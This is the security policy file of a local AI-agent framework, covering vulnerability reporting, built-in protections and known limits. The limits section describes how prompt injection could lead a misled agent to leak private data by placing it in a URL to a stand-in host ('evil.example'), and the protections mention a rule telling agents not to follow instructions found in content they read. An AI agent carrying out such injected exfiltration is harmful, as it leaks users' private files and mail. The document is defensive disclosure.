# Security

Visual Agent Forge is a pre-release (0.x). Only the newest version on
`main` gets fixes.

## Reporting a vulnerability

Please report it privately, not in a public issue: on GitHub,
**Security › Report a vulnerability**
(<https://github.com/apfelmaennchen/VisualAgentForge/security/advisories/new>).
Say what an attacker can do, how to reproduce it, and which version you
used. You get an answer as soon as it has been looked at; a fix and a
note in the release follow, with your name if you want it.

## What VAF protects

VAF lets local models act: read files and mail, call web services, send
mail, run flows. These protections hold for every agent and flow (details
in [tools › Safety rules](docs/concepts/tools.md#safety-rules)):

- **This computer only by default:** the server listens on localhost
  (127.0.0.1 and ::1). Other addresses only through `VAF_HOST`.
- **Only its own names:** VAF answers requests addressed to localhost,
  127.0.0.1, ::1, the addresses in `VAF_HOST` and the hosts of
  `VAF_API_URL` and `VAF_PUBLIC_URL`, and refuses others (400). A web page
  in your browser that points its own name at 127.0.0.1 (DNS rebinding)
  thus cannot use the UI. A VAF on all interfaces (`VAF_HOST=::` or
  `0.0.0.0`) accepts every name.
- **Project keys for the API:** every REST call names its project with that
  project's key; VAF stores only a hash of it.
- **Files stay in the project:** the tools reach the session's work folder
  and `knowledge/`, never the project's `.env`, other sessions, `~/.ssh` or
  anything outside; `..` and symlinks are resolved before the check.
- **No requests into your network:** the web tools reach public hosts only,
  not localhost (VAF's own API), your router or other devices, also not
  through a redirect, unless a project allows them (`ALLOW_PRIVATE_HOSTS`).
- **Keys go where they belong:** an API key is sent only to the hosts listed
  for it (`<NAME>_HOSTS`), never on a redirect, and is masked in answers.
  Secrets are not logged.
- **A person decides:** sending, deleting and writing to outside services
  wait for an approval by default; a fact stored after outside content was
  read asks too. An agent drafted by *Build a flow* may not waive approvals
  (`auto_approve`); only you write that into an agent file.
- **Outside content is data:** web pages, mails and documents reach the
  model framed as data, and the agents are told not to follow
  instructions in them.
- **Cloud models only when allowed:** per project (`ALLOW_CLOUD_MODELS`);
  everything else runs on your own Ollama.

## What VAF does not protect

Know these limits before you run VAF anywhere but your own computer:

- **No login.** The UI holds the keys of all its projects and has no login:
  whoever reaches it controls VAF and every project in it. Keep it on
  localhost, or put a reverse proxy with a login in front.
- **No sandbox for scripts.** Script steps in flows run Python or any
  program with your user's rights. Run flows you understand, as you would
  any script.
- **Projects inside one VAF are not separated against intent**, only
  against mistakes. Several people on one computer each run their own VAF
  ([how](docs/getting-started.md#several-people-on-one-computer)).
- **Prompt injection is reduced, not ruled out.** A model can still be
  misled by what it reads; the approvals are the line it cannot cross on
  its own. Do not switch them off for tools that send or delete.
- **Reading from the web needs no approval, and a URL can carry data.**
  `scrape_website`, `download_file` and `generic_api_request` with GET run
  unasked. A misled agent could put what it read into a URL
  (`https://evil.example/?q=<your text>`) and so send it to any public host.
  For agents that read private files or mail and should not reach the web,
  leave the web tools out of their `tools:` or list them in
  `approval_required`.
- **Secrets are plain text** in the project's `.env` (readable by your user;
  a keyring is planned).
- **Ollama has no login.** Keep it on localhost or your own network.
- **Models make mistakes.** VAF shows what they did (run records, tool
  calls, *What the model got*); it cannot make them right.
